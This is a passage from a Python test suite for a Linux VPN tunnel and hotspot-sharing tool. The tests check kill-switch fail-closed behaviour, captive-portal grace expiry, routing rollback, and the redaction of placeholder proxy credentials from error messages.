                self.assertEqual(out_deb.read_bytes(), deb_bytes)
            finally:
                srv.shutdown()

    # ── Regressions: Deadlocks, Portal Expiry, Status Parity & Proxy Import ──

    def _setup_mock_cz_share_env(self) -> tuple[Path, Path, Path, dict[str, str]]:
        share_run = self.base / "run-cz-share"
        share_conf = self.base / "cz-share.conf"
        (self.sys_net / "wlan0").mkdir(exist_ok=True)
        nm_state_dir = self.base / "mock-nm"
        nm_state_dir.mkdir(exist_ok=True)
        wifi_radio_file = nm_state_dir / "wifi_radio"
        wifi_radio_file.write_text("enabled\n", encoding="utf-8")
        con_up_file = nm_state_dir / "con_active"

        fake_bin = self.base / "fake-share-bin"
        fake_bin.mkdir(exist_ok=True)
        mock_nmcli = fake_bin / "nmcli"
        mock_nmcli.write_text(
            "#!/bin/sh\n"
            f'RADIO_FILE="{wifi_radio_file}"\n'
            f'CON_FILE="{con_up_file}"\n'
            'case "$*" in\n'
            '  "radio wifi") cat "$RADIO_FILE"; exit 0 ;;\n'
            '  *"connection add"*) exit 0 ;;\n'
            '  *"connection up cz-share"*) touch "$CON_FILE"; exit 0 ;;\n'
            '  *"connection delete cz-share"*) rm -f "$CON_FILE"; exit 0 ;;\n'
            '  *"connection show cz-share"*)\n'
            '    if [ -f "$CON_FILE" ]; then echo "activated"; exit 0; else exit 1; fi ;;\n'
            '  *) exit 0 ;;\n'
            'esac\n',
            encoding="utf-8",
        )
        mock_nmcli.chmod(0o755)
        for stub in ("iw", "logger"):
            sp = fake_bin / stub
            sp.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
            sp.chmod(0o755)

        cz_tunnel_wrap = fake_bin / "cz-tunnel-wrap"
        cz_tunnel_wrap.write_text(
            f'#!/bin/sh\nexec {shlex.quote(tool("cz-tunnel"))} "$@"\n',
            encoding="utf-8",
        )
        cz_tunnel_wrap.chmod(0o755)

        cz_share_script = REPO_ROOT / "scripts" / "cz-share"
        share_env = self.env(
            {
                "PATH": f"{fake_bin}:{os.environ.get('PATH', '')}",
                "CZ_SHARE_SANDBOX": "1",
                "CZ_SHARE_RUN_DIR": str(share_run),
                "CZ_SHARE_CONF_FILE": str(share_conf),
                "CZ_SHARE_STATE_FILE": str(share_run / "state"),
                "CZ_SHARE_SYS_NET": str(self.sys_net),
                "CZ_SHARE_BIN": str(cz_share_script),
                "CZ_TUNNEL_BIN": str(cz_tunnel_wrap),
                "CZ_TUNNEL_STATE_FILE": str(self.run_dir / "state.json"),
            }
        )
        return cz_share_script, share_run, con_up_file, share_env

    def test_travel_router_teardown_and_transitions_no_deadlock(self) -> None:
        cz_share_script, share_run, con_up_file, share_env = self._setup_mock_cz_share_env()

        def run_tunnel_bounded(*args: str, stdin_text: str | None = None) -> subprocess.CompletedProcess[str]:
            return subprocess.run(
                [tool("cz-tunnel"), *args],
                env=share_env,
                input=stdin_text,
                capture_output=True,
                text=True,
                timeout=4.0,
                check=False,
            )

        def run_share_bounded(*args: str) -> subprocess.CompletedProcess[str]:
            return subprocess.run(
                ["bash", str(cz_share_script), *args],
                env=share_env,
                capture_output=True,
                text=True,
                timeout=4.0,
                check=False,
            )

        r_imp = run_tunnel_bounded(
            "import",
            "--from",
            "stdin",
            "--name",
            "travel-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
        )
        self.assertEqual(r_imp.returncode, 0, r_imp.stderr)

        # ── Entry Point A: `cz-tunnel up --scene travel-router` (auto_started_share=True) ──
        # A1. Startup -> ordinary `cz-tunnel down`
        r_up = run_tunnel_bounded("up", "--scene", "travel-router", "--profile", "travel-wg")
        self.assertEqual(r_up.returncode, 0, r_up.stderr)
        self.assertTrue(con_up_file.exists())
        self.assertIn("MODE=hotspot", (share_run / "state").read_text(encoding="utf-8"))
        self.assertIn("UPLINK=travel-wg", (share_run / "state").read_text(encoding="utf-8"))
        st_up = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertEqual(st_up["status"], "up")
        self.assertEqual(st_up["badge"], "GW")
        self.assertIn('oifname "wlan0" ip daddr 10.42.0.0/24 accept', (self.run_dir / "nftables.conf").read_text())

        r_down = run_tunnel_bounded("down")
        self.assertEqual(r_down.returncode, 0, r_down.stderr)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        st_off = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertFalse(st_off["active"])
        self.assertEqual(st_off["status"], "off")
        self.assertFalse((self.run_dir / "nftables.conf").exists())

        # A2. Startup -> `cz-tunnel down --keep-killswitch` (this used to deadlock)
        self.assertEqual(run_tunnel_bounded("up", "--scene", "travel-router", "--profile", "travel-wg").returncode, 0)
        self.assertTrue(con_up_file.exists())
        r_hold = run_tunnel_bounded("down", "--keep-killswitch")
        self.assertEqual(r_hold.returncode, 0, r_hold.stderr)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        st_hold = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertFalse(st_hold["active"])
        self.assertEqual(st_hold["status"], "killswitch-hold")
        self.assertEqual(st_hold["badge"], "KILL")
        nft_hold = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn('oifname { "lo", "usb0" } accept', nft_hold)
        self.assertIn("dport { 53, 853 } drop", nft_hold)
        self.assertNotIn('oifname "wlan0" ip daddr 10.42.0.0/24 accept', nft_hold)
        self.assertEqual(run_tunnel_bounded("down").returncode, 0)

        # A3. Startup -> scene replacement (`travel-router` -> `shield`)
        self.assertEqual(run_tunnel_bounded("up", "--scene", "travel-router", "--profile", "travel-wg").returncode, 0)
        self.assertTrue(con_up_file.exists())
        r_rep = run_tunnel_bounded("up", "--scene", "shield", "--profile", "travel-wg")
        self.assertEqual(r_rep.returncode, 0, r_rep.stderr)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        st_rep = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertTrue(st_rep["active"])
        self.assertEqual(st_rep["scene"], "shield")
        self.assertEqual(st_rep["badge"], "WG")
        self.assertNotIn('oifname "wlan0" ip daddr 10.42.0.0/24 accept', (self.run_dir / "nftables.conf").read_text())
        self.assertEqual(run_tunnel_bounded("down").returncode, 0)

        # ── Entry Point B: `cz-share set-uplink travel-wg && cz-share hotspot` ──
        self.assertEqual(run_share_bounded("set-uplink", "travel-wg").returncode, 0)
        # B1. Shutdown via `cz-share off`
        self.assertEqual(run_share_bounded("hotspot").returncode, 0)
        self.assertTrue(con_up_file.exists())
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["badge"], "GW")
        self.assertEqual(run_share_bounded("off").returncode, 0)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["status"], "off")
        self.assertFalse((self.run_dir / "nftables.conf").exists())

        # B2. Shutdown via `cz-tunnel down` (must also stop downstream hotspot so sharing never leaks unencrypted!)
        self.assertEqual(run_share_bounded("hotspot").returncode, 0)
        self.assertTrue(con_up_file.exists())
        self.assertEqual(run_tunnel_bounded("down").returncode, 0)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["status"], "off")
        self.assertFalse((self.run_dir / "nftables.conf").exists())

        # B3. Shutdown via `cz-tunnel down --keep-killswitch` + scene replacement
        self.assertEqual(run_share_bounded("hotspot").returncode, 0)
        self.assertEqual(run_tunnel_bounded("down", "--keep-killswitch").returncode, 0)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["badge"], "KILL")
        self.assertEqual(run_share_bounded("off").returncode, 0)
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["status"], "off")

        self.assertEqual(run_share_bounded("hotspot").returncode, 0)
        self.assertEqual(run_tunnel_bounded("up", "--scene", "shield", "--profile", "travel-wg").returncode, 0)
        self.assertFalse(con_up_file.exists())
        self.assertIn("MODE=off", (share_run / "state").read_text(encoding="utf-8"))
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["scene"], "shield")
        self.assertEqual(run_tunnel_bounded("down").returncode, 0)

    def test_portal_grace_cold_start_stale_state_skipped_unit_and_auto_expiry(self) -> None:
        unit_text = (REPO_ROOT / "overlays" / "systemd" / "cz-tunnel-portal-grace.service").read_text(encoding="utf-8")
        self.assertNotIn("ConditionPathExists", unit_text)

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "grace-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
        )
        # Ensure cold-start condition: zero pre-existing state.json!
        state_file = self.run_dir / "state.json"
        state_file.unlink(missing_ok=True)
        self.assertFalse(state_file.exists())

        watch_env = {
            "CZ_TUNNEL_FAKE_SPAWN_WATCHER": "1",
            "CZ_TUNNEL_PORTAL_POLL_INTERVAL": "0.2",
            "CZ_TUNNEL_PORTAL_MIN_WAIT": "999",
        }
        try:
            # 1. Skipped systemd unit on cold start MUST fail closed and leave zero state.json / permissive nftables
            r_skip = self.run_cli(
                "up",
                "--scene",
                "shield",
                "--profile",
                "grace-wg",
                "--dns",
                "portal-grace=30",
                "--storage",
                "ephemeral",
                extra_env={**watch_env, "CZ_TUNNEL_FAKE_SKIP_UNITS": "cz-tunnel-portal-grace.service"},
            )
            self.assertNotEqual(r_skip.returncode, 0)
            self.assertFalse(state_file.exists())
            self.assertFalse((self.run_dir / "nftables.conf").exists())

            # 2. Cold start with no state.json -> watcher starts AFTER state.json is published and auto-expires
            #    without ANY manual status, verify, or _portal-grace-watch invocation!
            r_cold = self.run_cli(
                "up",
                "--scene",
                "shield",
                "--profile",
                "grace-wg",
                "--dns",
                "portal-grace=5",
                "--storage",
                "ephemeral",
                extra_env=watch_env,
            )
            self.assertEqual(r_cold.returncode, 0, r_cold.stderr)
            st_init = json.loads(state_file.read_text(encoding="utf-8"))
            self.assertEqual(st_init["status"], "portal-grace")
            self.assertEqual(st_init["badge"], "PORTAL")
            self.assertIsInstance(st_init["portal_grace_until"], int)
            pid_file = self.run_dir / ".fake-portal-watcher.pid"
            self.assertTrue(pid_file.is_file(), "Background portal watcher PID was not spawned")

            deadline = time.monotonic() + 7.5
            expired_state = st_init
            while time.monotonic() < deadline:
                expired_state = json.loads(state_file.read_text(encoding="utf-8"))
                if expired_state.get("status") == "up":
                    break
                time.sleep(0.25)
            self.assertEqual(expired_state["status"], "up", f"Cold-start portal-grace did not auto-expire: {expired_state}")
            self.assertEqual(expired_state["badge"], "WG")
            self.assertIsNone(expired_state["portal_grace_until"])
            self.assertEqual(expired_state["switches"]["dns"], "tunnel-strict")
            nft_after_cold = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
            self.assertIn("dport { 53, 853 } drop", nft_after_cold)
            self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_after_cold)

            # 3. Replacement starting from stale `killswitch-hold` state.json -> watcher sees new deadline & auto-expires
            self.assertEqual(self.run_cli("down", "--keep-killswitch", extra_env=watch_env).returncode, 0)
            self.assertEqual(json.loads(state_file.read_text(encoding="utf-8"))["status"], "killswitch-hold")

            r_rep = self.run_cli(
                "up",
                "--scene",
                "shield",
                "--profile",
                "grace-wg",
                "--dns",
                "portal-grace=5",
                "--storage",
                "ephemeral",
                extra_env=watch_env,
            )
            self.assertEqual(r_rep.returncode, 0, r_rep.stderr)
            self.assertEqual(json.loads(state_file.read_text(encoding="utf-8"))["badge"], "PORTAL")

            deadline2 = time.monotonic() + 7.5
            rep_state = {}
            while time.monotonic() < deadline2:
                rep_state = json.loads(state_file.read_text(encoding="utf-8"))
                if rep_state.get("status") == "up":
                    break
                time.sleep(0.25)
            self.assertEqual(rep_state.get("status"), "up", f"Replacement portal-grace did not auto-expire: {rep_state}")
            self.assertEqual(rep_state.get("badge"), "WG")

            # 4. Skipped watcher on `cz-tunnel portal-grace` immediately restores strict protection
            r_pg_skip = self.run_cli(
                "portal-grace",
                "--seconds",
                "60",
                extra_env={**watch_env, "CZ_TUNNEL_FAKE_SKIP_UNITS": "cz-tunnel-portal-grace.service"},
            )
            self.assertNotEqual(r_pg_skip.returncode, 0)
            st_restored = json.loads(state_file.read_text(encoding="utf-8"))
            self.assertEqual(st_restored["status"], "up")
            self.assertEqual(st_restored["badge"], "WG")
            self.assertIn("dport { 53, 853 } drop", (self.run_dir / "nftables.conf").read_text(encoding="utf-8"))
        finally:
            self.run_cli("down", extra_env=watch_env)

    def test_portal_expiration_fails_closed_on_routing_conflict_or_dns_failure(self) -> None:
        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "expiry-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
        )

        # ── Case A: Persistent routing rule priority 155 conflict at expiration ──
        self.assertEqual(
            self.run_cli(
                "up",
                "--scene",
                "shield",
                "--profile",
                "expiry-wg",
                "--dns",
                "portal-grace=120",
                "--storage",
                "ephemeral",
            ).returncode,
            0,
        )
        # Force deadline past due
        st_p = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        st_p["portal_grace_until"] = int(time.time()) - 1
        self.replace_state(st_p)

        conflict_env = {"CZ_TUNNEL_FOREIGN_RULE_PRIOS": "155"}
        r_watch = self.run_cli("_portal-grace-watch", extra_env=conflict_env)
        self.assertEqual(r_watch.returncode, 0, r_watch.stderr)

        st_after = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertFalse(st_after["active"])
        self.assertEqual(st_after["status"], "killswitch-hold")
        self.assertEqual(st_after["badge"], "KILL")
        self.assertIsNone(st_after["portal_grace_until"])
        nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn('oifname { "lo", "usb0" } accept', nft_txt)
        self.assertIn("ip daddr 10.55.0.0/24 accept", nft_txt)
        self.assertIn("dport { 53, 853 } drop", nft_txt)
        self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_txt)

        # Repeated recovery/watcher/reconcile/activation attempts under persistent conflict stay fail-closed!
        self.assertEqual(self.run_cli("_portal-grace-watch", extra_env=conflict_env).returncode, 0)
        self.assertEqual(self.run_cli("_reconcile", extra_env=conflict_env).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=conflict_env).stdout.strip(), "KILL")
        r_retry = self.run_cli("up", "--scene", "shield", "--profile", "expiry-wg", extra_env=conflict_env)
        self.assertNotEqual(r_retry.returncode, 0)
        self.assertEqual(json.loads((self.run_dir / "state.json").read_text())["status"], "killswitch-hold")
        self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', (self.run_dir / "nftables.conf").read_text())
        self.assertEqual(self.run_cli("down").returncode, 0)

        # ── Case B: DNS /etc/resolv.conf write failure at expiration ──
        if os.geteuid() != 0:
            ro_dir = self.base / "ro-etc"
            ro_dir.mkdir()
            ro_resolv = ro_dir / "resolv.conf"
            ro_resolv.write_text("nameserver 192.168.1.1\n", encoding="utf-8")
            dns_env = {"CZ_TUNNEL_RESOLV_CONF": str(ro_resolv)}
            try:
                self.assertEqual(
                    self.run_cli(
                        "up",
                        "--scene",
                        "shield",
                        "--profile",
                        "expiry-wg",
                        "--dns",
                        "portal-grace=120",
                        "--storage",
                        "persistent",
                        extra_env=dns_env,
                    ).returncode,
                    0,
                )
                st_d = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
                st_d["portal_grace_until"] = int(time.time()) - 1
                self.replace_state(st_d)

                # Make directory read-only so atomic_write(ro_resolv) fails with PermissionError
                ro_dir.chmod(0o555)
                r_watch_dns = self.run_cli("_portal-grace-watch", extra_env=dns_env)
                self.assertEqual(r_watch_dns.returncode, 0, r_watch_dns.stderr)
                st_dns_fail = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
                self.assertFalse(st_dns_fail["active"])
                self.assertEqual(st_dns_fail["status"], "killswitch-hold")
                self.assertEqual(st_dns_fail["badge"], "KILL")
                nft_dns_fail = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
                self.assertIn('oifname { "lo", "usb0" } accept', nft_dns_fail)
                self.assertIn("dport { 53, 853 } drop", nft_dns_fail)
                self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_dns_fail)
            finally:
                ro_dir.chmod(0o755)
                self.run_cli("down", extra_env=dns_env)

        # ── Case C: Detached watcher subprocess expiring into conflict does NOT self-SIGTERM ──
        net_state_c = self.base / "fake_net_watcher_spawn.json"
        net_state_c.write_text(
            json.dumps(
                {
                    "ifaces": {
                        "lo": {"addrs": ["127.0.0.1/8"], "up": True},
                        "wlan0": {"addrs": ["192.168.1.50/24"], "up": True},
                        "usb0": {"addrs": ["10.55.0.1/24"], "up": True},
                    },
                    "rules": {"-4": [], "-6": []},
                    "routes": {"-4": {"main": {}}, "-6": {"main": {}}},
                    "nft_table": None,
                    "ip_forward": "0",
                }
            ),
            encoding="utf-8",
        )
        spawn_env = {
            "CZ_TUNNEL_FAKE_SPAWN_WATCHER": "1",
            "CZ_TUNNEL_FAKE_NET_STATE": str(net_state_c),
            "CZ_TUNNEL_PORTAL_POLL_INTERVAL": "0.05",
            "CZ_TUNNEL_PORTAL_MIN_WAIT": "999",
        }
        try:
            self.assertEqual(
                self.run_cli(
                    "up",
                    "--scene",
                    "shield",
                    "--profile",
                    "expiry-wg",
                    "--dns",
                    "portal-grace=120",
                    "--storage",
                    "ephemeral",
                    extra_env=spawn_env,
                ).returncode,
                0,
            )
            # Inject foreign priority 155 rule while detached watcher is running and expire deadline
            ns_data = json.loads(net_state_c.read_text(encoding="utf-8"))
            ns_data["rules"]["-4"].append({"priority": 155, "spec": "from all lookup 250"})
            net_state_c.write_text(json.dumps(ns_data), encoding="utf-8")
            st_c = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            st_c["portal_grace_until"] = int(time.time()) - 1
            self.replace_state(st_c)

            # Wait purely for detached watcher (zero CLI status/_reconcile polling)
            deadline = time.monotonic() + 2.5
            while time.monotonic() < deadline:
                cur_c = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
                if cur_c.get("status") == "killswitch-hold":
                    break
                time.sleep(0.05)
            st_c_after = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            self.assertFalse(st_c_after["active"])
            self.assertEqual(st_c_after["status"], "killswitch-hold")
            self.assertEqual(st_c_after["badge"], "KILL")
            self.assertFalse((self.run_dir / ".fake-portal-watcher.pid").exists())
        finally:
            self.run_cli("down", extra_env=spawn_env)

    def test_persistent_portal_grace_expires_with_only_its_state_folder_writable(self) -> None:
        unit = (REPO_ROOT / "overlays/systemd/cz-tunnel-portal-grace.service").read_text(encoding="utf-8").splitlines()
        self.assertIn("ProtectSystem=strict", unit)
        self.assertIn("StateDirectory=cz-tunnel", unit)
        self.assertIn("StateDirectoryMode=0700", unit)

        var_lib = self.base / "ro-var-lib"
        state_dir = var_lib / "cz-tunnel"
        state_dir.mkdir(parents=True, mode=0o700)
        resolv = self.base / "grace-resolv.conf"
        resolv.write_text("nameserver 192.168.1.1\n", encoding="utf-8")
        extra = {"CZ_TUNNEL_VAR_LIB_DIR": str(state_dir), "CZ_TUNNEL_RESOLV_CONF": str(resolv)}
        imported = self.run_cli(
            "import", "--from", "stdin", "--name", "grace-wg", "--storage", "persistent",
            stdin_text=self._sample_wg_conf(), extra_env=extra,
        )
        self.assertEqual(imported.returncode, 0, imported.stderr)
        var_lib.chmod(0o555)
        try:
            up = self.run_cli(
                "up", "--scene", "shield", "--profile", "grace-wg", "--dns", "portal-grace=60",
                "--storage", "persistent", extra_env=extra,
            )
            self.assertEqual(up.returncode, 0, up.stderr)
            state = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            self.assertEqual(state["badge"], "PORTAL")
            state["portal_grace_until"] = int(time.time()) - 1
            self.replace_state(state)

            watch = self.run_cli("_portal-grace-watch", extra_env=extra)
            self.assertEqual(watch.returncode, 0, watch.stderr)
            state = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            self.assertEqual((state["status"], state["badge"]), ("up", "WG"))
            self.assertEqual((state_dir / "resolv.conf.bak").read_text(encoding="utf-8"), "nameserver 192.168.1.1\n")
            self.assertEqual(stat.S_IMODE(state_dir.stat().st_mode), 0o700)
            self.assertIn("nameserver 1.1.1.1", resolv.read_text(encoding="utf-8"))
        finally:
            var_lib.chmod(0o755)
            self.run_cli("down", extra_env=extra)

    def test_errors_are_one_line_and_never_show_a_credential(self) -> None:
        wg_text = self._sample_wg_conf()
        bad_wg = wg_text.replace("[Peer]", "[Pear]")
        secret_key = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
        cases = [
            ("socks5://alice:t0psecret@proxy.example", "t0psecret"),
            ("socks5://alice:t0psecret@proxy.example:70000", "t0psecret"),
            ("socks5://alice:t0psecret@[::1", "t0psecret"),
            ("socks5://alice:t0p/secret@proxy.example:1080", "t0p"),
            ("socks5://alice:t0p secret@proxy.example:1080", "t0p"),
            ("https://bob:t0psecret@proxy.example:0", "t0psecret"),
            ("https://subscription.example/t0psecret", "t0psecret"),
            ("ssh://op:t0psecret@", "t0psecret"),
            ("ssh://op:t0psecret@c2.example:70000", "t0psecret"),
            ("ssh://op%3At0psecret@c2.example", "t0psecret"),
            ("op:t0psecret@", "t0psecret"),
            ("trojan://t0psecret", "t0psecret"),
            ("trojan://t0psecret@[::1", "t0psecret"),
            ("vless://t0psecret@node.example:70000", "t0psecret"),
            ("ss://aes-256-gcm:t0psecret@[::1", "t0psecret"),
            ("vmess://dDBwc2VjcmV0", "dDBwc2VjcmV0"),
            ("ligolo://op:t0psecret@c2.example:70000", "t0psecret"),
            ("tailscale://tskey-auth-t0psecret?routes=bad", "t0psecret"),
            ("tskey-auth-t0psecret?login_server=https://bob:t0psecret@hs.example", "t0psecret"),
            (bad_wg, secret_key),
            (wg_text.replace("203.0.113.55:51820", "[::1"), secret_key),
            (wg_text.replace("BBBB=", "BB"), secret_key),
        ]
        runs = [(("import", "--from", "stdin"), text, secret) for text, secret in cases]
        runs += [
            (("up", "--scene", "shield", "--upstream", "socks5://alice:t0psecret@proxy.example"), None, "t0psecret"),
            (("up", "--scene", "surgical", "--upstream", "ssh://op:t0psecret@c2.example:0x16"), None, "t0psecret"),
            (("up", "--scene", "shield", "--engine", "sing-box", "--upstream", "t0psecret"), None, "t0psecret"),
            (("up", "--profile", "tskey-auth-t0psecret"), None, "t0psecret"),
            (("up", "--profile", "alice:t0psecret"), None, "t0psecret"),
            (("import", "--from", "stdin", "--name", "a:t0psecret@h"), "socks5://192.0.2.1:1080", "t0psecret"),
        ]
        sing_box = {"CZ_TUNNEL_BIN_SING_BOX": "/bin/true"}
        for args, text, secret in runs:
            with self.subTest(args=args, text=text):
                r = self.run_cli(*args, stdin_text=text, extra_env=sing_box)
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertRegex(r.stderr, r"\Acz-tunnel: [^\n]+\n\Z")
                self.assertNotIn(secret, r.stdout + r.stderr)
        # The rest of the address stays, because it is what the user has to correct.
        r = self.run_cli("import", "--from", "stdin", stdin_text="socks5://alice:t0psecret@proxy.example:70000")
        self.assertIn("'socks5://***@proxy.example:70000'", r.stderr)

    def test_unreadable_files_and_wrong_types_give_one_error_line(self) -> None:
        binary = self.base / "binary.conf"
        binary.write_bytes(b"\xff\xfe[Interface]")
        broken = self.base / "broken.json"
        broken.write_text("{", encoding="utf-8")
        wg = {"engine": "wg", "wg_setconf": self._sample_wg_conf().split("Address")[0] + "[Peer]\nPublicKey = " + "B" * 43 + "=\n"}
        for args, text in [
            (("import", "--from", "file", str(binary)), None),
            (("import", "--from", "stdin"), '{"engine": "hev", "name": 5, "upstream": "nope"}'),
            (("import", "--from", "stdin"), json.dumps({**wg, "name": "a", "addresses": ["10.0.0.300/32"]})),
            (("import", "--from", "stdin"), json.dumps({**wg, "name": "a", "dns_servers": ["dns.example"]})),
            (("up", "--scene", "shield", "--engine", "sing-box", "--upstream", str(broken)), None),
        ]:
            with self.subTest(args=args, text=text):
                r = self.run_cli(*args, stdin_text=text, extra_env={"CZ_TUNNEL_BIN_SING_BOX": "/bin/true"})
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertRegex(r.stderr, r"\Acz-tunnel: [^\n]+\n\Z")

    def test_incremental_routing_rollback_at_every_operation_boundary(self) -> None:
        net_state_file = self.base / "fake_net_state_rollback.json"
        initial_net = {
            "ifaces": {
                "lo": {"addrs": ["127.0.0.1/8"], "up": True},
                "wlan0": {"addrs": ["192.168.1.50/24"], "up": True},
                "usb0": {"addrs": ["10.55.0.1/24"], "up": True},
            },
            "rules": {
                "-4": [
                    {"priority": 0, "spec": "from all lookup local"},
                    {"priority": 32766, "spec": "from all lookup main"},
                ],
                "-6": [
                    {"priority": 0, "spec": "from all lookup local"},
                    {"priority": 32766, "spec": "from all lookup main"},
                ],
            },
            "routes": {
                "-4": {
                    "main": {"default": ["default", "via", "192.168.1.1", "dev", "wlan0"]},
                    "155": {"198.51.100.0/24": ["198.51.100.0/24", "dev", "wlan0"]},
                },
                "-6": {"main": {}},
            },
            "nft_table": None,
            "ip_forward": "0",
        }
        net_state_file.write_text(json.dumps(initial_net, indent=2) + "\n", encoding="utf-8")
        extra = {"CZ_TUNNEL_FAKE_NET_STATE": str(net_state_file)}

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "rollback-wg-a",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(endpoint="203.0.113.10:51820"),
            extra_env=extra,
        )
        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "rollback-wg-b",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(endpoint="203.0.113.20:51820"),
            extra_env=extra,
        )

        fail_boundaries = [
            "route replace default dev wg0 table 155",
            "rule add priority 150",
            "rule add priority 152",
            "rule add priority 153",
            "rule add priority 155",
            "nft -f",
        ]

        # 1. From OFF: failure at every operation boundary leaves network state identical to initial_net!
        for boundary in fail_boundaries:
            r_fail = self.run_cli(
                "up",
                "--scene",
                "shield",
                "--profile",
                "rollback-wg-a",
                "--lan-bypass",
                "on",
                "--storage",
                "ephemeral",
                extra_env={**extra, "CZ_TUNNEL_FAKE_NET_FAIL_MATCH": boundary},
            )
            self.assertNotEqual(r_fail.returncode, 0, f"Expected failure at {boundary}")
            after_off = json.loads(net_state_file.read_text(encoding="utf-8"))
            self.assertEqual(after_off, initial_net, f"Leaked resources after failure from OFF at {boundary}")
            self.assertFalse((self.run_dir / "state.json").exists())

        # 2. Replacing an active session (`sidekick` C-TUN over usb0 -> `shield` failing at each boundary):
        #    every partial wg0/rule/route acquisition is unwound and `sidekick` C-TUN snapshot is restored verbatim!
        r_base = self.run_cli(
            "up",
            "--scene",
            "sidekick",
            "--scope",
            "global-tun",
            "--engine",
            "hev",
            "--upstream",
            "socks5://10.55.0.2:1080",
            "--storage",
            "ephemeral",
            extra_env=extra,
        )
        self.assertEqual(r_base.returncode, 0, r_base.stderr)
        active_snap = json.loads(net_state_file.read_text(encoding="utf-8"))

        for boundary in fail_boundaries:
            (self.run_dir / ".fake_net_failed_once").unlink(missing_ok=True)
            r_rep_fail = self.run_cli(
                "up",
                "--scene",
                "shield",
                "--profile",
                "rollback-wg-b",
                "--lan-bypass",
                "on",
                "--storage",
                "ephemeral",
                extra_env={
                    **extra,
                    "CZ_TUNNEL_FAKE_NET_FAIL_MATCH": boundary,
                    "CZ_TUNNEL_FAKE_NET_FAIL_ONCE": "1",
                },
            )
            self.assertNotEqual(r_rep_fail.returncode, 0, f"Expected replacement failure at {boundary}")
            after_rep = json.loads(net_state_file.read_text(encoding="utf-8"))
            self.assertEqual(after_rep, active_snap, f"Replacement rollback drifted at boundary {boundary}")
            st_cur = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
            self.assertTrue(st_cur["active"])
            self.assertEqual(st_cur["scene"], "sidekick")
            self.assertEqual(st_cur["badge"], "TUN")

        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertEqual(json.loads(net_state_file.read_text(encoding="utf-8")), initial_net)

    def test_complete_ipv4_ipv6_rule_route_and_table_ownership(self) -> None:
        net_state_file = self.base / "fake_net_state_ownership.json"
        seeded_net = {
            "ifaces": {
                "lo": {"addrs": ["127.0.0.1/8"], "up": True},
                "wlan0": {"addrs": ["192.168.1.50/24"], "up": True},
                "lan0": {"addrs": ["192.168.10.5/24"], "up": True},
                "usb0": {"addrs": ["10.55.0.1/24"], "up": True},
            },
            "rules": {
                "-4": [
                    {"priority": 0, "spec": "from all lookup local"},
                    {"priority": 200, "spec": "fwmark 0x99 lookup 200"},
                    {"priority": 32766, "spec": "from all lookup main"},
                ],
                "-6": [
                    {"priority": 0, "spec": "from all lookup local"},
                    {"priority": 200, "spec": "fwmark 0x99 lookup 200"},
                    {"priority": 32766, "spec": "from all lookup main"},
                ],
            },
            "routes": {
                "-4": {
                    "main": {
                        "default": ["default", "via", "192.168.1.1", "dev", "wlan0"],
                        "10.55.0.2/32": ["10.55.0.2/32", "via", "10.55.0.254", "dev", "usb0"],
                        "10.200.0.0/24": ["10.200.0.0/24", "via", "192.168.10.1", "dev", "lan0"],
                    },
                    "155": {
